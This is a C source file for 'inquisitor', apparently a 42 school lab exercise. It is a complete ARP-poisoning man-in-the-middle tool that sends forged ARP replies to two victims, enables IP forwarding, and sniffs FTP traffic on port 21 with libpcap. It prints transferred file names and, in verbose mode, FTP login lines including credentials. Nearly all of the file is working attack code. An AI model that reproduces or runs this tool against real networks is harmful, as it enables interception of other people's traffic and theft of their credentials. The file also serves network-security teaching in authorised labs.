/*
 * inquisitor — ARP poisoning full-duplex + sniffing de FTP (42 Piscine, módulo 7)
 *
 *   ./inquisitor [-v] [-i IFACE] <IP-src> <MAC-src> <IP-target> <MAC-target>
 *
 *   IP-src / MAC-src       primera víctima  (p. ej. el cliente FTP)
 *   IP-target / MAC-target segunda víctima (p. ej. el servidor FTP)
 *   -v                     modo verboso: todo el tráfico FTP, incluido login
 *   -i IFACE               interfaz a usar (si no, se elige la de la subred
 *                          de IP-src; si no, la primera no loopback)
 *
 * Qué hace:
 *   1. Envía cada segundo dos ARP replies (full duplex):
 *        a la víctima src:    "IP-target está en MAC-atacante"
 *        a la víctima target: "IP-src está en MAC-atacante"
 *   2. Activa ip_forward en el kernel para reenviar el tráfico entre ambas.
 *   3. Escucha con libpcap el puerto TCP 21 y muestra en tiempo real los
 *      nombres de fichero de los comandos RETR / STOR / APPE / STOU.
 *      Con -v muestra todas las líneas (de cliente y servidor), login aparte.
 *   4. Con SIGINT/SIGTERM (Ctrl+C) para, RESTAURA las tablas ARP de las dos
 *      víctimas con sus MACs verdaderas y deja ip_forward como estaba.
 *
 * Solo IPv4. Solo Linux. Uso exclusivo en laboratorio autorizado.
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <ctype.h>
#include <errno.h>
#include <ifaddrs.h>
#include <net/if.h>
#include <netinet/in.h>
#include <poll.h>
#include <pcap/pcap.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <unistd.h>

#define ARP_FRAME_LEN 42
#define MAX_FLOWS 16
#define LINE_BUF 2048

struct mac {
    uint8_t b[6];
};

struct config {
    char iface[IFNAMSIZ];
    uint32_t ip_src;        /* network byte order */
    uint32_t ip_target;
    uint32_t ip_me;
    struct mac mac_src;
    struct mac mac_target;
    struct mac mac_me;
    int verbose;
    pcap_t *send_handle;
};

static volatile sig_atomic_t g_stop = 0;

/* ------------------------------------------------------------------ */
/* utilidades                                                          */
/* ------------------------------------------------------------------ */
static void on_signal(int sig)
{
    (void)sig;
    g_stop = 1;
}

static void mac_to_str(const struct mac *m, char out[18])
{
    snprintf(out, 18, "%02x:%02x:%02x:%02x:%02x:%02x",
             m->b[0], m->b[1], m->b[2], m->b[3], m->b[4], m->b[5]);
}

static int parse_mac(const char *s, struct mac *m)
{
    unsigned int v[6];
    char extra;
    if (sscanf(s, "%2x:%2x:%2x:%2x:%2x:%2x%c",
               &v[0], &v[1], &v[2], &v[3], &v[4], &v[5], &extra) != 6)
        return -1;
    for (int i = 0; i < 6; i++) {
        if (v[i] > 0xff)
            return -1;
        m->b[i] = (uint8_t)v[i];
    }
    return 0;
}

static void ip_to_str(uint32_t ip, char out[INET_ADDRSTRLEN])
{
    struct in_addr a;
    a.s_addr = ip;
    inet_ntop(AF_INET, &a, out, INET_ADDRSTRLEN);
}

static int get_iface_info(const char *iface, uint32_t *ip, struct mac *mac)
{
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    struct ifreq ifr_mac, ifr_ip;
    if (fd < 0)
        return -1;
    memset(&ifr_mac, 0, sizeof(ifr_mac));
    memset(&ifr_ip, 0, sizeof(ifr_ip));
    size_t name_len = strlen(iface);
    if (name_len >= IFNAMSIZ)
        name_len = IFNAMSIZ - 1;
    memcpy(ifr_mac.ifr_name, iface, name_len);
    memcpy(ifr_ip.ifr_name, iface, name_len);
    if (ioctl(fd, SIOCGIFHWADDR, &ifr_mac) < 0) {
        close(fd);
        return -1;
    }
    memcpy(mac->b, ifr_mac.ifr_hwaddr.sa_data, 6);
    if (ioctl(fd, SIOCGIFADDR, &ifr_ip) < 0) {
        close(fd);
        return -1;
    }
    *ip = ((struct sockaddr_in *)&ifr_ip.ifr_addr)->sin_addr.s_addr;
    close(fd);
    return 0;
}

/* Elige interfaz: la que está en la misma subred que ip_src; si no, la
 * primera no-loopback con IPv4. */
static int pick_iface(uint32_t ip_src, char out[IFNAMSIZ])
{
    struct ifaddrs *list = NULL, *ifa;
    char fallback[IFNAMSIZ] = "";
    if (getifaddrs(&list) < 0)
        return -1;
    for (ifa = list; ifa != NULL; ifa = ifa->ifa_next) {
        if (!ifa->ifa_addr || ifa->ifa_addr->sa_family != AF_INET)
            continue;
        if (!(ifa->ifa_flags & IFF_UP) || (ifa->ifa_flags & IFF_LOOPBACK))
            continue;
        if (!strcmp(ifa->ifa_name, "lo"))
            continue;
        if (fallback[0] == '\0')
            snprintf(fallback, sizeof(fallback), "%s", ifa->ifa_name);
        if (ifa->ifa_netmask) {
            uint32_t addr = ((struct sockaddr_in *)ifa->ifa_addr)->sin_addr.s_addr;
            uint32_t mask = ((struct sockaddr_in *)ifa->ifa_netmask)->sin_addr.s_addr;
            if ((addr & mask) == (ip_src & mask)) {
                snprintf(out, IFNAMSIZ, "%s", ifa->ifa_name);
                freeifaddrs(list);
                return 0;
            }
        }
    }
    freeifaddrs(list);
    if (fallback[0] != '\0') {
        snprintf(out, IFNAMSIZ, "%s", fallback);
        return 0;
    }
    return -1;
}

/* ------------------------------------------------------------------ */
/* ARP                                                                 */
/* ------------------------------------------------------------------ */
static void build_arp(uint8_t frame[ARP_FRAME_LEN],
                      const struct mac *eth_dst, const struct mac *eth_src,
                      const struct mac *sha, uint32_t spa,
                      const struct mac *tha, uint32_t tpa)
{
    memcpy(frame, eth_dst->b, 6);
    memcpy(frame + 6, eth_src->b, 6);
    frame[12] = 0x08;
    frame[13] = 0x06;                        /* EtherType ARP */
    frame[14] = 0x00;
    frame[15] = 0x01;                        /* htype Ethernet */
    frame[16] = 0x08;
    frame[17] = 0x00;                        /* ptype IPv4 */
    frame[18] = 6;                           /* hlen */
    frame[19] = 4;                           /* plen */
    frame[20] = 0x00;
    frame[21] = 0x02;                        /* op = reply */
    memcpy(frame + 22, sha->b, 6);           /* sender hardware address */
    memcpy(frame + 28, &spa, 4);             /* sender protocol address */
    memcpy(frame + 32, tha->b, 6);           /* target hardware address */
    memcpy(frame + 38, &tpa, 4);             /* target protocol address */
}

static int send_frame(pcap_t *h, const uint8_t *frame, size_t len)
{
    if (pcap_inject(h, frame, len) < 0)
        return -1;
    return 0;
}

/* Envenena: a src le decimos que target está en nuestra MAC; a target le
 * decimos que src está en nuestra MAC. */
static void poison_once(struct config *c)
{
    uint8_t f[ARP_FRAME_LEN];

    build_arp(f, &c->mac_src, &c->mac_me,
              &c->mac_me, c->ip_target, &c->mac_src, c->ip_src);
    send_frame(c->send_handle, f, sizeof(f));

    build_arp(f, &c->mac_target, &c->mac_me,
              &c->mac_me, c->ip_src, &c->mac_target, c->ip_target);
    send_frame(c->send_handle, f, sizeof(f));
}

/* Restaura: a src le decimos la MAC verdadera de target, y al revés. */
static void restore_arp(struct config *c)
{
    uint8_t f[ARP_FRAME_LEN];
    for (int i = 0; i < 5; i++) {
        build_arp(f, &c->mac_src, &c->mac_target,
                  &c->mac_target, c->ip_target, &c->mac_src, c->ip_src);
        send_frame(c->send_handle, f, sizeof(f));

        build_arp(f, &c->mac_target, &c->mac_src,
                  &c->mac_src, c->ip_src, &c->mac_target, c->ip_target);
        send_frame(c->send_handle, f, sizeof(f));
        usleep(100000);
    }
}

static void *poison_loop(void *arg)
{
    struct config *c = arg;
    while (!g_stop) {
        poison_once(c);
        for (int i = 0; i < 10 && !g_stop; i++)
            usleep(100000);                  /* 1 s en trozos de 100 ms */
    }
    return NULL;
}

/* ------------------------------------------------------------------ */
/* ip_forward                                                          */
/* ------------------------------------------------------------------ */
static int set_ip_forward(int *previous)
{
    FILE *fp = fopen("/proc/sys/net/ipv4/ip_forward", "r");
    if (!fp)
        return -1;
    if (fscanf(fp, "%d", previous) != 1) {
        fclose(fp);
        return -1;
    }
    fclose(fp);
    if (*previous == 1)
        return 0;                        /* ya está activo: no hay que escribir */
    fp = fopen("/proc/sys/net/ipv4/ip_forward", "w");
    if (!fp)
        return -1;
    fputs("1\n", fp);
    fclose(fp);
    return 0;
}

static void restore_ip_forward(int previous)
{
    FILE *fp = fopen("/proc/sys/net/ipv4/ip_forward", "w");
    if (!fp)
        return;
    fprintf(fp, "%d\n", previous);
    fclose(fp);
}

/* ------------------------------------------------------------------ */
/* FTP: reensamblado por flujo y parseo de líneas                      */
/* ------------------------------------------------------------------ */
struct ftpflow {
    int used;
    uint32_t client_ip, server_ip;
    uint16_t client_port, server_port;
    char buf[2][LINE_BUF];   /* 0 = cliente -> servidor, 1 = servidor -> cliente */
    size_t len[2];
};

static struct ftpflow g_flows[MAX_FLOWS];
static int g_flow_next = 0;

static struct ftpflow *flow_get(uint32_t cip, uint16_t cport,
                                uint32_t sip, uint16_t sport)
{
    for (int i = 0; i < MAX_FLOWS; i++) {
        struct ftpflow *f = &g_flows[i];
        if (f->used && f->client_ip == cip && f->client_port == cport &&
            f->server_ip == sip && f->server_port == sport)
            return f;
    }
    /* reutiliza el siguiente hueco (circular) */
    struct ftpflow *f = &g_flows[g_flow_next];
    g_flow_next = (g_flow_next + 1) % MAX_FLOWS;
    memset(f, 0, sizeof(*f));
    f->used = 1;
    f->client_ip = cip;
    f->client_port = cport;
    f->server_ip = sip;
    f->server_port = sport;
    return f;
}

static int starts_with_ci(const char *s, const char *prefix)
{
    return strncasecmp(s, prefix, strlen(prefix)) == 0;
}

static void handle_ftp_line(const struct config *c, int from_client, char *line)
{
    /* quitar \r final */
    size_t n = strlen(line);
    while (n > 0 && (line[n - 1] == '\r' || line[n - 1] == '\n'))
        line[--n] = '\0';
    if (n == 0)
        return;

    if (!from_client) {
        if (c->verbose)
            printf("[FTP] S: %s\n", line);
        return;
    }

    if (c->verbose)
        printf("[FTP] C: %s\n", line);

    const char *cmd = NULL;
    if (starts_with_ci(line, "RETR "))
        cmd = "RETR";
    else if (starts_with_ci(line, "STOR "))
        cmd = "STOR";
    else if (starts_with_ci(line, "APPE "))
        cmd = "APPE";
    else if (starts_with_ci(line, "STOU "))
        cmd = "STOU";

    if (cmd != NULL) {
        const char *name = line + strlen(cmd) + 1;
        printf("[FTP] %s %s\n", cmd, name);   /* nombre de fichero en tiempo real */
    }
}

static void ftp_feed(const struct config *c, struct ftpflow *f, int dir,
                     const uint8_t *payload, size_t len)
{
    size_t *cur = &f->len[dir];
    char *buf = f->buf[dir];

    /* si el buffer está lleno sin '\n', lo tiramos para no bloquear */
    if (*cur >= LINE_BUF - 1) {
        *cur = 0;
    }
    size_t space = LINE_BUF - 1 - *cur;
    size_t take = (len < space) ? len : space;
    for (size_t i = 0; i < take; i++) {
        char ch = (char)payload[i];
        if (ch == '\n') {
            buf[*cur] = '\0';
            handle_ftp_line(c, dir == 0, buf);
            *cur = 0;
        } else {
            buf[(*cur)++] = ch;
        }
    }
    buf[*cur] = '\0';
    /* lo que sobró de payload (más de LINE_BUF) se descarta */
}

static void process_packet(const struct config *c,
                           const struct pcap_pkthdr *hdr, const uint8_t *pkt)
{
    if (hdr->caplen < 14)
        return;
    uint16_t ethertype = (uint16_t)((pkt[12] << 8) | pkt[13]);
    if (ethertype != 0x0800)
        return;                              /* solo IPv4 */
    if (hdr->caplen < 14 + 20)
        return;
    size_t ip_off = 14;
    uint8_t ihl = (pkt[ip_off] & 0x0f) * 4;
    if (ihl < 20 || hdr->caplen < ip_off + ihl + 20)
        return;
    if ((pkt[ip_off + 9]) != 6)
        return;                              /* solo TCP */
    uint32_t src_ip, dst_ip;
    memcpy(&src_ip, pkt + ip_off + 12, 4);
    memcpy(&dst_ip, pkt + ip_off + 16, 4);
    size_t tcp_off = ip_off + ihl;
    uint16_t sport = (uint16_t)((pkt[tcp_off] << 8) | pkt[tcp_off + 1]);
    uint16_t dport = (uint16_t)((pkt[tcp_off + 2] << 8) | pkt[tcp_off + 3]);
    if (sport != 21 && dport != 21)
        return;
    uint8_t data_off = (pkt[tcp_off + 12] >> 4) * 4;
    if (data_off < 20)
        return;
    size_t payload_off = tcp_off + data_off;
    if (hdr->caplen <= payload_off)
        return;
    const uint8_t *payload = pkt + payload_off;
    size_t payload_len = hdr->caplen - payload_off;

    int dir;
    uint32_t cip, sip;
    uint16_t cport, sport_port;
    if (dport == 21) {
        dir = 0;
        cip = src_ip; cport = sport; sip = dst_ip; sport_port = dport;
    } else {
        dir = 1;
        cip = dst_ip; cport = dport; sip = src_ip; sport_port = sport;
    }
    struct ftpflow *f = flow_get(cip, cport, sip, sport_port);
    ftp_feed(c, f, dir, payload, payload_len);
}

/* ------------------------------------------------------------------ */
/* main                                                                */
/* ------------------------------------------------------------------ */
static struct config g_cfg;

static void usage(const char *prog)
{
    fprintf(stderr,
        "Usage: %s [-v] [-i IFACE] <IP-src> <MAC-src> <IP-target> <MAC-target>\n"
        "  ARP poisoning full-duplex entre dos victimas IPv4 y sniffing de FTP.\n"
        "  -v  muestra todo el trafico FTP (incluido login)\n"
        "  -i  interfaz de red (por defecto, la de la subred de IP-src)\n",
        prog);
}

int main(int argc, char **argv)
{
    struct config *c = &g_cfg;
    char errbuf[PCAP_ERRBUF_SIZE];
    int i;
    int positional = 0;
    const char *pos[4] = {NULL, NULL, NULL, NULL};

    setvbuf(stdout, NULL, _IOLBF, 0);

    memset(c, 0, sizeof(*c));
    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
            usage(argv[0]);
            return 0;
        } else if (!strcmp(argv[i], "-v")) {
            c->verbose = 1;
        } else if (!strcmp(argv[i], "-i")) {
            if (i + 1 >= argc) {
                fprintf(stderr, "inquisitor: -i needs an interface\n");
                return 2;
            }
            snprintf(c->iface, sizeof(c->iface), "%s", argv[++i]);
        } else if (argv[i][0] == '-') {
            fprintf(stderr, "inquisitor: unknown option %s\n", argv[i]);
            usage(argv[0]);
            return 2;
        } else {
            if (positional >= 4) {
                fprintf(stderr, "inquisitor: too many arguments\n");
                usage(argv[0]);
                return 2;
            }
            pos[positional++] = argv[i];
        }
    }
    if (positional != 4) {
        fprintf(stderr, "inquisitor: expected 4 arguments, got %d\n", positional);
        usage(argv[0]);
        return 2;
    }
    if (inet_pton(AF_INET, pos[0], &c->ip_src) != 1) {
        fprintf(stderr, "inquisitor: invalid IPv4 for IP-src: %s\n", pos[0]);
        return 2;
    }
    if (inet_pton(AF_INET, pos[2], &c->ip_target) != 1) {
        fprintf(stderr, "inquisitor: invalid IPv4 for IP-target: %s\n", pos[2]);
        return 2;
    }
    if (parse_mac(pos[1], &c->mac_src) < 0) {
        fprintf(stderr, "inquisitor: invalid MAC for MAC-src: %s\n", pos[1]);
        return 2;
    }
    if (parse_mac(pos[3], &c->mac_target) < 0) {
        fprintf(stderr, "inquisitor: invalid MAC for MAC-target: %s\n", pos[3]);
        return 2;
    }
    if (c->ip_src == c->ip_target) {
        fprintf(stderr, "inquisitor: IP-src and IP-target are the same\n");
        return 2;
    }

    if (c->iface[0] == '\0') {
        if (pick_iface(c->ip_src, c->iface) < 0) {
            fprintf(stderr, "inquisitor: cannot pick an interface; use -i\n");
            return 1;
        }
    }
    if (get_iface_info(c->iface, &c->ip_me, &c->mac_me) < 0) {
        fprintf(stderr, "inquisitor: cannot get IP/MAC of %s: %s\n",
                c->iface, strerror(errno));
        return 1;
    }

    char s_src[INET_ADDRSTRLEN], s_tgt[INET_ADDRSTRLEN], s_me[INET_ADDRSTRLEN];
    char m_src[18], m_tgt[18], m_me[18];
    ip_to_str(c->ip_src, s_src);
    ip_to_str(c->ip_target, s_tgt);
    ip_to_str(c->ip_me, s_me);
    mac_to_str(&c->mac_src, m_src);
    mac_to_str(&c->mac_target, m_tgt);
    mac_to_str(&c->mac_me, m_me);

    printf("[*] interface %s  attacker %s (%s)\n", c->iface, s_me, m_me);
    printf("[*] victim A %s (%s)  <->  victim B %s (%s)\n",
           s_src, m_src, s_tgt, m_tgt);

    int prev_forward = 0;
    int forward_ok = 0;
    if (set_ip_forward(&prev_forward) < 0)
        fprintf(stderr, "inquisitor: warning: cannot enable ip_forward "
                        "(will still run; forwarding may fail)\n");
    else {
        forward_ok = 1;
        printf("[*] ip_forward=1 (was %d)\n", prev_forward);
    }

    /* handle para capturar (timeout 200 ms para atender señales) */
    pcap_t *cap = pcap_open_live(c->iface, 65535, 1, 200, errbuf);
    if (!cap) {
        fprintf(stderr, "inquisitor: pcap_open_live: %s\n", errbuf);
        if (forward_ok)
            restore_ip_forward(prev_forward);
        return 1;
    }
    struct bpf_program fp;
    if (pcap_compile(cap, &fp, "tcp and port 21", 1, PCAP_NETMASK_UNKNOWN) < 0) {
        fprintf(stderr, "inquisitor: pcap_compile: %s\n", pcap_geterr(cap));
        pcap_close(cap);
        restore_ip_forward(prev_forward);
        return 1;
    }
    if (pcap_setfilter(cap, &fp) < 0) {
        fprintf(stderr, "inquisitor: pcap_setfilter: %s\n", pcap_geterr(cap));
        pcap_freecode(&fp);
        pcap_close(cap);
        restore_ip_forward(prev_forward);
        return 1;
    }
    pcap_freecode(&fp);

    /* handle para inyectar (propio, separado del de captura) */
    c->send_handle = pcap_open_live(c->iface, 68, 0, 1, errbuf);
    if (!c->send_handle) {
        fprintf(stderr, "inquisitor: cannot open inject handle: %s\n", errbuf);
        pcap_close(cap);
        restore_ip_forward(prev_forward);
        return 1;
    }

    signal(SIGINT, on_signal);
    signal(SIGTERM, on_signal);
    signal(SIGPIPE, SIG_IGN);

    pthread_t th;
    if (pthread_create(&th, NULL, poison_loop, c) != 0) {
        fprintf(stderr, "inquisitor: cannot start poison thread\n");
        pcap_close(c->send_handle);
        pcap_close(cap);
        restore_ip_forward(prev_forward);
        return 1;
    }

    printf("[*] ARP poisoning full-duplex active. Sniffing FTP (tcp/21). "
           "Ctrl+C to stop and restore.\n");

    /* Captura en modo no bloqueante + poll() con timeout: así el bucle
     * comprueba g_stop cada 200 ms aunque no pase ni un paquete (con mmap,
     * pcap_next_ex puede quedarse bloqueado ignorando el timeout). */
    if (pcap_setnonblock(cap, 1, errbuf) < 0)
        fprintf(stderr, "inquisitor: warning: pcap_setnonblock: %s\n", errbuf);
    int pcap_fd = pcap_get_selectable_fd(cap);
    while (!g_stop) {
        if (pcap_fd >= 0) {
            struct pollfd pfd;
            pfd.fd = pcap_fd;
            pfd.events = POLLIN;
            pfd.revents = 0;
            int pr = poll(&pfd, 1, 200);
            if (pr <= 0)
                continue;                /* timeout o EINTR: mira g_stop */
        } else {
            usleep(200000);
        }
        int r;
        struct pcap_pkthdr *hdr = NULL;
        const uint8_t *pkt = NULL;
        while (!g_stop && (r = pcap_next_ex(cap, &hdr, &pkt)) == 1) {
            process_packet(c, hdr, pkt);
        }
        if (r == -1) {
            fprintf(stderr, "inquisitor: pcap error: %s\n", pcap_geterr(cap));
            break;
        }
    }

    g_stop = 1;
    pthread_join(th, NULL);
    restore_arp(c);
    printf("[*] ARP tables restored. Bye.\n");

    if (forward_ok)
        restore_ip_forward(prev_forward);
    pcap_close(c->send_handle);
    pcap_close(cap);
    return 0;
}
